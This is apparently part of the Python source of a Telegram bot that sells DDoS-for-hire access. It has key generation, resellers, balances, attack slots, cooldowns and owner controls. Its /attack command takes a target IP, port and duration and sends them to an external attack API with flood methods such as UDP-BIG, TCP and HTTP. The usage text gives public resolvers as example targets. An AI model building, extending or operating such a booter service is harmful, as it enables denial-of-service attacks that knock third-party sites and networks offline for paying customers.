async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    total_users = len(user_keys)
    active_users = len([u for u in user_keys if has_valid_access(u)])
    total_keys = len(active_keys)
    used_keys = len([k for k in active_keys if active_keys[k].get('used')])
    active_attacks = get_active_slots_count()
    text = (
        "Bot Statistics\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"Users Total: {total_users}\n"
        f"Users Active: {active_users}\n"
        f"Keys Total: {total_keys}\n"
        f"Keys Used: {used_keys}\n"
        f"Attacks Active: {active_attacks}\n"
        f"Slots: {bot_settings['total_slots']}\n"
        f"Resellers: {len(resellers)}\n\n"
        f"Bot On: {'Yes' if bot_settings['bot_enabled'] else 'No'}\n"
        f"Maintenance: {'Yes' if bot_settings['maintenance'] else 'No'}"
    )
    await update.message.reply_text(text)

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    stopped = 0
    for slot in attack_slots:
        if slot['active']:
            try:
                await context.bot.edit_message_text(
                    chat_id=slot['chat_id'],
                    message_id=slot['message_id'],
                    text="Attack stopped by admin!"
                )
            except:
                pass
            slot['active'] = False
            slot['user_id'] = None
            slot['group_id'] = None
            slot['username'] = None
            slot['end_time'] = None
            slot['target'] = None
            slot['message_id'] = None
            slot['chat_id'] = None
            slot['duration'] = None
            stopped += 1
    await update.message.reply_text(f"Stopped {stopped} attacks!")

# ════════════════════════════════════════════════════
#              🔧 SETTINGS
# ════════════════════════════════════════════════════

async def setglobalcooldown_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /setglobalcooldown <seconds>")
            return
        cooldown = int(context.args[0])
        bot_settings['global_cooldown'] = cooldown
        await update.message.reply_text(f"✅ Global cooldown: {format_time(cooldown)}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setcooldownuser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /setcooldownuser <id> <seconds>")
            return
        uid = int(context.args[0])
        cooldown = int(context.args[1])
        if uid not in user_settings:
            user_settings[uid] = {}
        user_settings[uid]['cooldown'] = cooldown
        await update.message.reply_text(f"✅ User {uid} cooldown: {format_time(cooldown)}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setcooldowngroup_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /setcooldowngroup <group_id> <seconds>")
            return
        group_id = int(context.args[0])
        cooldown = int(context.args[1])
        if group_id not in group_settings:
            group_settings[group_id] = {}
        group_settings[group_id]['cooldown'] = cooldown
        await update.message.reply_text(f"✅ Group {group_id} cooldown: {format_time(cooldown)}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setmaxtimeuser_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /setmaxtimeuser <id> <seconds>")
            return
        uid = int(context.args[0])
        max_time = int(context.args[1])
        if uid not in user_settings:
            user_settings[uid] = {}
        user_settings[uid]['max_time'] = max_time
        await update.message.reply_text(f"✅ User {uid} max time: {format_time(max_time)}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setmaxtimegroup_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 2:
            await update.message.reply_text("Usage: /setmaxtimegroup <group_id> <seconds>")
            return
        group_id = int(context.args[0])
        max_time = int(context.args[1])
        if group_id not in group_settings:
            group_settings[group_id] = {}
        group_settings[group_id]['max_time'] = max_time
        await update.message.reply_text(f"✅ Group {group_id} max time: {format_time(max_time)}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def addport_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /addport <port>")
            return
        port = int(context.args[0])
        if port in blocked_ports:
            await update.message.reply_text("❌ Already blocked!")
            return
        blocked_ports.append(port)
        await update.message.reply_text(f"✅ Blocked port {port}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def removeport_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /removeport <port>")
            return
        port = int(context.args[0])
        if port not in blocked_ports:
            await update.message.reply_text("❌ Not blocked!")
            return
        blocked_ports.remove(port)
        await update.message.reply_text(f"✅ Unblocked port {port}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def addip_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /addip <ip>")
            return
        ip = context.args[0]
        if ip in blocked_ips:
            await update.message.reply_text("❌ Already blocked!")
            return
        blocked_ips.append(ip)
        await update.message.reply_text(f"✅ Blocked IP {ip}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def removeip_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /removeip <ip>")
            return
        ip = context.args[0]
        if ip not in blocked_ips:
            await update.message.reply_text("❌ Not blocked!")
            return
        blocked_ips.remove(ip)
        await update.message.reply_text(f"✅ Unblocked IP {ip}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setapikey_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /setapikey <new_key>")
            return
        new_key = context.args[0]
        old_key = api_config['key']
        api_config['key'] = new_key
        await update.message.reply_text(f"✅ API Key Updated!\nOld: {old_key}\nNew: {new_key}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setapiurl_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /setapiurl <new_url>")
            return
        new_url = context.args[0]
        old_url = api_config['url']
        api_config['url'] = new_url
        await update.message.reply_text(f"✅ API URL Updated!\nOld: {old_url}\nNew: {new_url}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def setmethod_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text(
                "Usage: /setmethod <method>\n\n"
                "Available methods:\n"
                "UDP-BIG, UDP-SMALL, TCP, HTTP, etc."
            )
            return
        method = context.args[0].upper()
        bot_settings['attack_method'] = method
        await update.message.reply_text(f"✅ Attack method set to: {method}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def apiconfig_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    await update.message.reply_text(
        "API Configuration\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"URL: {api_config['url']}\n"
        f"Key: {api_config['key']}\n"
        f"Method: {bot_settings.get('attack_method', 'UDP-BIG')}\n\n"
        "Change:\n/setapikey <key>\n/setapiurl <url>\n/setmethod <method>"
    )

async def approve_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /approve <group_id>")
            return
        group_id = int(context.args[0])
        approved_groups[group_id] = {
            'approved_at': time.time(),
            'approved_by': update.effective_user.id
        }
        await update.message.reply_text(f"✅ Approved group {group_id}")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def revoke_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    try:
        if len(context.args) != 1:
            await update.message.reply_text("Usage: /revoke <group_id>")
            return
        group_id = int(context.args[0])
        if group_id in approved_groups:
            del approved_groups[group_id]
            await update.message.reply_text(f"✅ Revoked group {group_id}")
        else:
            await update.message.reply_text("❌ Group not approved!")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def groups_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        await update.message.reply_text("❌ Owner only!")
        return
    if not approved_groups:
        await update.message.reply_text("No approved groups!")
        return
    text = "Approved Groups\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    for gid, data in approved_groups.items():
        date = datetime.fromtimestamp(data['approved_at']).strftime('%d-%m-%Y')
        text += f"ID: {gid}\nDate: {date}\n\n"
    text += f"Total: {len(approved_groups)}"
    await update.message.reply_text(text)

# ════════════════════════════════════════════════════
#              👤 USER COMMANDS
# ════════════════════════════════════════════════════

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if is_owner(user_id):
        active_count = get_active_slots_count()
        available_count = bot_settings['total_slots'] - active_count
        active_users = len([u for u in user_keys if has_valid_access(u)])
        unused_keys = len([k for k in active_keys if not active_keys[k]['used']])
        text = (
            "Admin Status\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Slots Active: {active_count}/{bot_settings['total_slots']}\n"
            f"Slots Free: {available_count}\n"
            f"Users Active: {active_users}\n"
            f"Keys Total: {len(active_keys)}\n"
            f"Keys Unused: {unused_keys}\n"
            f"Max Time: {format_time(bot_settings['max_attack_time'])}\n"
            f"Cooldown: {format_time(bot_settings['global_cooldown']) if bot_settings['global_cooldown'] > 0 else 'None'}\n"
            f"Bot: {'ON' if bot_settings['bot_enabled'] else 'OFF'}\n"
            f"Maintenance: {'ON' if bot_settings['maintenance'] else 'OFF'}"
        )
        await update.message.reply_text(text)
        return
    if has_valid_access(user_id):
        remaining = get_remaining_time(user_id)
        expiry_time = datetime.fromtimestamp(user_keys[int(user_id)]['expiry'])
        user_active = any(slot['active'] and slot['user_id'] == user_id for slot in attack_slots)
        cooldown_remaining = get_user_cooldown(user_id)
        cooldown_text = f"\nCooldown: {format_time(cooldown_remaining)}" if cooldown_remaining > 0 else ""
        text = (
            "Your Status\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Access: Active\n"
            f"Time Left: {format_time(remaining)}\n"
            f"Expires: {expiry_time.strftime('%d-%m-%Y %H:%M')}\n"
            f"Status: {'Attacking' if user_active else 'Ready'}{cooldown_text}\n\n"
            f"Slots Free: {bot_settings['total_slots'] - get_active_slots_count()}/{bot_settings['total_slots']}"
        )
    else:
        text = (
            "No Access\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Get key from: {OWNER_USERNAME}\n"
            "Use: /activate <key>"
        )
    await update.message.reply_text(text)

async def user_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if is_banned(user_id):
        await update.message.reply_text("❌ You are banned!")
        return
    if not has_valid_access(user_id):
        await update.message.reply_text(
            f"No Active Access\n\nGet key from: {OWNER_USERNAME}\nUse: /activate <key>"
        )
        return
    user_data = user_keys[int(user_id)]
    remaining = get_remaining_time(user_id)
    expiry_time = datetime.fromtimestamp(user_data['expiry'])
    activated_time = datetime.fromtimestamp(user_data['activated_at'])
    max_time = get_max_attack_time(user_id)
    cooldown = get_user_cooldown(user_id)
    text = (
        "Your Account\n"
        "━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"ID: {user_id}\n"
        f"Key: {user_data.get('key', 'N/A')}\n"
        f"Time Left: {format_time(remaining)}\n"
        f"Expires: {expiry_time.strftime('%d-%m-%Y %H:%M')}\n"
        f"Activated: {activated_time.strftime('%d-%m-%Y')}\n\n"
        f"Max Attack: {format_time(max_time)}\n"
        f"Cooldown: {format_time(cooldown) if cooldown > 0 else 'None'}\n"
        f"Slots Free: {bot_settings['total_slots'] - get_active_slots_count()}/{bot_settings['total_slots']}"
    )
    await update.message.reply_text(text)

async def running_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    active_count = get_active_slots_count()
    if active_count == 0:
        await update.message.reply_text("No active attacks!")
        return
    text = f"Active Attacks ({active_count})\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    for slot in attack_slots:
        if slot['active']:
            remaining = int(slot['end_time'] - time.time())
            text += (
                f"Slot {slot['slot_id']}\n"
                f"Target: {slot['target']}\n"
                f"User: {slot['username']}\n"
                f"Time Left: {format_time(remaining)}\n\n"
            )
    await update.message.reply_text(text)

async def verify_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not bot_settings.get('channel_verify', False):
        await update.message.reply_text("✅ Verification disabled!")
        return
    is_member = await check_channel_membership(user_id, context)
    if is_member:
        await update.message.reply_text("✅ You are verified!")
    else:
        keyboard = [[InlineKeyboardButton("Join Channel", url=CHANNEL_LINK)]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await update.message.reply_text(
            "Please join our channel first!\nThen use /verify again",
            reply_markup=reply_markup
        )

# ════════════════════════════════════════════════════
#              🔥 ATTACK COMMAND
# ════════════════════════════════════════════════════

async def attack_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    chat_id = update.effective_chat.id
    available_slot = None

    if not bot_settings.get('bot_enabled', True):
        await update.message.reply_text("Bot is currently disabled!")
        return

    if bot_settings.get('maintenance', False):
        msg = bot_settings.get('maintenance_msg', 'Under maintenance')
        await update.message.reply_text(f"Maintenance Mode\n\n{msg}")
        return

    if is_banned(user_id):
        ban_data = banned_users.get(user_id, {})
        reason = ban_data.get('reason', 'No reason')
        await update.message.reply_text(f"❌ You are banned!\nReason: {reason}")
        return

    if bot_settings.get('channel_verify', False):
        is_member = await check_channel_membership(user_id, context)
        if not is_member:
            keyboard = [[InlineKeyboardButton("Join Channel", url=CHANNEL_LINK)]]
            reply_markup = InlineKeyboardMarkup(keyboard)
            await update.message.reply_text(
                "Join channel first!\nUse /verify after joining",
                reply_markup=reply_markup
            )
            return

    if chat_id < 0:
        if not is_group_approved(chat_id) and not is_owner(user_id):
            await update.message.reply_text(f"Group not approved!\nContact {OWNER_USERNAME}")
            return

    if not (is_owner(user_id) or is_admin(user_id) or has_valid_access(user_id)):
        await update.message.reply_text(
            f"No Access!\n\nGet key from: {OWNER_USERNAME}\nUse: /activate <key>"
        )
        return

    if not is_owner(user_id):
        cooldown_remaining = get_user_cooldown(user_id)
        if cooldown_remaining > 0:
            await update.message.reply_text(f"Cooldown Active!\nWait: {format_time(cooldown_remaining)}")
            return

    available_slot = get_available_slot()
    if not available_slot:
        await update.message.reply_text(
            f"All Slots Busy!\nActive: {get_active_slots_count()}/{bot_settings['total_slots']}\nUse /running to see attacks"
        )
        return

    try:
        if len(context.args) != 3:
            await update.message.reply_text(
                "Attack Format:\n/attack <IP> <PORT> <TIME>\n\n"
                "Examples:\n/attack 1.1.1.1 80 60\n/attack 8.8.8.8 443 120"
            )
            return

        ip = context.args[0]
        port = int(context.args[1])
        duration = int(context.args[2])

        if not (1 <= port <= 65535):
            await update.message.reply_text("❌ Port must be 1-65535")
            return

        if port in blocked_ports:
            await update.message.reply_text(f"❌ Port {port} is blocked!")
            return

        if ip in blocked_ips:
            await update.message.reply_text(f"❌ IP {ip} is blocked!")
            return

        max_time = get_max_attack_time(user_id, chat_id if chat_id < 0 else None)
        if not (10 <= duration <= max_time):
            await update.message.reply_text(f"❌ Time must be 10-{max_time}s\nMax: {format_time(max_time)}")
            return

        available_slot['active'] = True
        available_slot['user_id'] = user_id
        available_slot['group_id'] = chat_id if chat_id < 0 else None
        available_slot['username'] = f"@{username}"
        available_slot['end_time'] = time.time() + duration
        available_slot['target'] = f"{ip}:{port}"
        available_slot['chat_id'] = chat_id
        available_slot['duration'] = duration

        if not is_owner(user_id) and bot_settings['global_cooldown'] > 0:
            user_cooldowns[int(user_id)] = time.time() + duration + bot_settings['global_cooldown']

        initial_msg = await update.message.reply_text(
            "Launching Attack...\n"
            "━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Target: {ip}:{port}\n"
            f"Duration: {duration}s\n"
            f"User: @{username}\n"
            f"Slot: #{available_slot['slot_id']}\n"
            "Status: Connecting...\n\nPlease wait..."
        )

        available_slot['message_id'] = initial_msg.message_id

        # Get method from settings
        method = bot_settings.get('attack_method', 'UDP-BIG')
        api_result = await make_api_request(ip, port, duration, method)
        status_message = api_result['message']

        await context.bot.edit_message_text(
            chat_id=available_slot['chat_id'],
            message_id=available_slot['message_id'],
            text=(
                "Attack Running!\n"
                "━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"Target: {ip}:{port}\n"
                f"Duration: {duration}s\n"
                f"Remaining: {duration}s\n"
                f"User: @{username}\n"
                f"Slot: #{available_slot['slot_id']}\n"
                f"Method: {method}\n"
                f"API: {status_message}\n"
                "Progress: [░░░░░░░░░░] 0%\n\nUpdates every 10s..."
            )
        )

        asyncio.create_task(
            update_attack_countdown(context.bot, available_slot, username, ip, port, duration, method)
        )

    except ValueError:
        if available_slot:
            available_slot['active'] = False
        await update.message.reply_text("Port and time must be numbers!")
    except Exception as e:
        if available_slot:
            available_slot['active'] = False
        await update.message.reply_text(f"Error: {str(e)}")

async def update_attack_countdown(bot, slot, username, ip, port, total_duration, method):
    await asyncio.sleep(10)
    while slot['active']:
        try:
            remaining = int(slot['end_time'] - time.time())
            if remaining <= 0:
                try:
                    await bot.edit_message_text(
                        chat_id=slot['chat_id'],
                        message_id=slot['message_id'],
                        text=(
                            "Attack Completed!\n"
                            "━━━━━━━━━━━━━━━━━━━━━\n\n"
                            f"Target: {slot['target']}\n"
                            f"User: @{username}\n"
                            f"Slot: #{slot['slot_id']}\n"
                            f"Duration: {total_duration}s\n"
                            f"Method: {method}\n"
                            "Progress: [██████████] 100%\n"
                            "Status: Finished\n\n"
                            f"Slot #{slot['slot_id']} is now free!"
                        )
                    )
                except:
                    pass
                slot['active'] = False
                slot['user_id'] = None
                slot['group_id'] = None
                slot['username'] = None
                slot['end_time'] = None
                slot['target'] = None
                slot['message_id'] = None
                slot['chat_id'] = None
                slot['duration'] = None
                break
            bar, percent = get_progress_bar(remaining, total_duration)
            try:
                await bot.edit_message_text(
                    chat_id=slot['chat_id'],
                    message_id=slot['message_id'],
                    text=(
                        "Attack Running!\n"
                        "━━━━━━━━━━━━━━━━━━━━━\n\n"
                        f"Target: {slot['target']}\n"
                        f"Remaining: {format_time(remaining)}\n"
                        f"User: @{username}\n"
                        f"Slot: #{slot['slot_id']}\n"
                        f"Method: {method}\n"
                        f"Progress: [{bar}] {percent}%\n\nUpdates every 10s..."
                    )
                )
            except:
                pass
            await asyncio.sleep(10)
        except Exception as e:
            print(f"Error: {e}")
            await asyncio.sleep(10)

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    user_id = query.from_user.id

    if query.data == "help":
        if is_owner(user_id):
            text = (
                "Owner Commands\n"
                "━━━━━━━━━━━━━━━━━━━━━\n\n"
                "/gen <name> <time>\n"
                "/keys - List keys\n"
                "/delkey <key>\n"
                "/extendkey <id> <time>\n"
                "/extendallkey <time>\n"
                "/down <id> <time>\n"
                "/ban /unban /tban\n"
                "/add_reseller /remove_reseller\n"
                "/block_reseller /unblock_reseller\n"
                "/all_resellers\n"
                "/saldoadd /saldoremove /saldo\n"
                "/broadcast /broadcastpaid\n"
                "/broadcastreseller\n"
                "/maintenance /ok\n"
                "/on /off\n"
                "/approve /revoke /groups\n"
                "/addport /removeport\n"
                "/addip /removeip\n"
                "/setglobalcooldown\n"
                "/setcooldownuser\n"
                "/setcooldowngroup\n"
                "/setmaxtimeuser\n"
                "/setmaxtimegroup\n"
                "/setapikey /setapiurl\n"
                "/setmethod\n"
                "/apiconfig\n"
                "/delexpkey\n"
                "/stop /stats\n"
                "/running /status"
            )
        elif is_reseller(user_id):
            text = (
                "Reseller Commands\n"
                "━━━━━━━━━━━━━━━━━━━━━\n\n"
                "/gen <name> <time>\n"
                "/keys - Your keys\n"
                "/delkey <key>\n"
                "/activate <key>\n"
                "/attack <ip> <port> <time>\n"
                "/user - Your info\n"
                "/running - Active attacks"
            )
        else:
            text = (
                "User Commands\n"
                "━━━━━━━━━━━━━━━━━━━━━\n\n"
                "/activate <key>\n"
                "/attack <ip> <port> <time>\n"
                "/user - Your info\n"
                "/status - Bot status\n"
                "/running - Active attacks\n\n"
                f"Get key: {OWNER_USERNAME}"
            )
        await query.message.reply_text(text)

    elif query.data == "status":
        if has_valid_access(user_id):
            remaining = get_remaining_time(user_id)
            cooldown = get_user_cooldown(user_id)
            cooldown_text = f"\nCooldown: {format_time(cooldown)}" if cooldown > 0 else ""
            available = bot_settings['total_slots'] - get_active_slots_count()
            await query.message.reply_text(
                "Your Status\n"
                "━━━━━━━━━━━━━━━━━━━━━\n\n"
                f"Time Left: {format_time(remaining)}{cooldown_text}\n"
                f"Slots Free: {available}/{bot_settings['total_slots']}\n"
                "Use /attack to launch!"
            )
        else:
            await query.message.reply_text(
                f"No Access!\n\nGet key: {OWNER_USERNAME}\nUse /activate <key>"
            )

# ════════════════════════════════════════════════════
#              🚀 MAIN FUNCTION
# ════════════════════════════════════════════════════

def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("gen", gen_command))
    app.add_handler(CommandHandler("activate", activate_command))
    app.add_handler(CommandHandler("keys", keys_command))
    app.add_handler(CommandHandler("delkey", delkey_command))
    app.add_handler(CommandHandler("extendkey", extendkey_command))
    app.add_handler(CommandHandler("extendallkey", extendallkey_command))
    app.add_handler(CommandHandler("down", down_command))
    app.add_handler(CommandHandler("delexpkey", delexpkey_command))
    app.add_handler(CommandHandler("keyusers", keyusers_command))
    app.add_handler(CommandHandler("ban", ban_command))
    app.add_handler(CommandHandler("unban", unban_command))
    app.add_handler(CommandHandler("tban", tban_command))
    app.add_handler(CommandHandler("add_reseller", add_reseller_command))
    app.add_handler(CommandHandler("remove_reseller", remove_reseller_command))
    app.add_handler(CommandHandler("block_reseller", block_reseller_command))
    app.add_handler(CommandHandler("unblock_reseller", unblock_reseller_command))
    app.add_handler(CommandHandler("all_resellers", all_resellers_command))
    app.add_handler(CommandHandler("saldoadd", saldoadd_command))
    app.add_handler(CommandHandler("saldoremove", saldoremove_command))
    app.add_handler(CommandHandler("saldo", saldo_command))
    app.add_handler(CommandHandler("broadcast", broadcast_command))
    app.add_handler(CommandHandler("broadcastreseller", broadcastreseller_command))
    app.add_handler(CommandHandler("broadcastpaid", broadcastpaid_command))
    app.add_handler(CommandHandler("maintenance", maintenance_command))
    app.add_handler(CommandHandler("ok", ok_command))
    app.add_handler(CommandHandler("on", on_command))
    app.add_handler(CommandHandler("off", off_command))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("setglobalcooldown", setglobalcooldown_command))
    app.add_handler(CommandHandler("setcooldownuser", setcooldownuser_command))
    app.add_handler(CommandHandler("setcooldowngroup", setcooldowngroup_command))
    app.add_handler(CommandHandler("setmaxtimeuser", setmaxtimeuser_command))
    app.add_handler(CommandHandler("setmaxtimegroup", setmaxtimegroup_command))
    app.add_handler(CommandHandler("addport", addport_command))
    app.add_handler(CommandHandler("removeport", removeport_command))
    app.add_handler(CommandHandler("addip", addip_command))
    app.add_handler(CommandHandler("removeip", removeip_command))
    app.add_handler(CommandHandler("setapikey", setapikey_command))
    app.add_handler(CommandHandler("setapiurl", setapiurl_command))
    app.add_handler(CommandHandler("setmethod", setmethod_command))
    app.add_handler(CommandHandler("apiconfig", apiconfig_command))
    app.add_handler(CommandHandler("approve", approve_command))
    app.add_handler(CommandHandler("revoke", revoke_command))
    app.add_handler(CommandHandler("groups", groups_command))
    app.add_handler(CommandHandler("attack", attack_command))
    app.add_handler(CommandHandler("status", status_command))
    app.add_handler(CommandHandler("user", user_command))
    app.add_handler(CommandHandler("running", running_command))
    app.add_handler(CommandHandler("verify", verify_command))
    app.add_handler(CallbackQueryHandler(button_callback))

    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print(f"  {BOT_NAME} - STARTED!")
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print(f"Owner     : {OWNER_USERNAME}")
    print(f"Owner ID  : {OWNER_ID}")
    print(f"Slots     : {bot_settings['total_slots']}")
    print(f"Max Time  : {bot_settings['max_attack_time']}s")
    print(f"API URL   : {api_config['url']}")
    print(f"Method    : {bot_settings.get('attack_method', 'UDP-BIG')}")
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    print("Bot running! Waiting for commands...")
    print("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()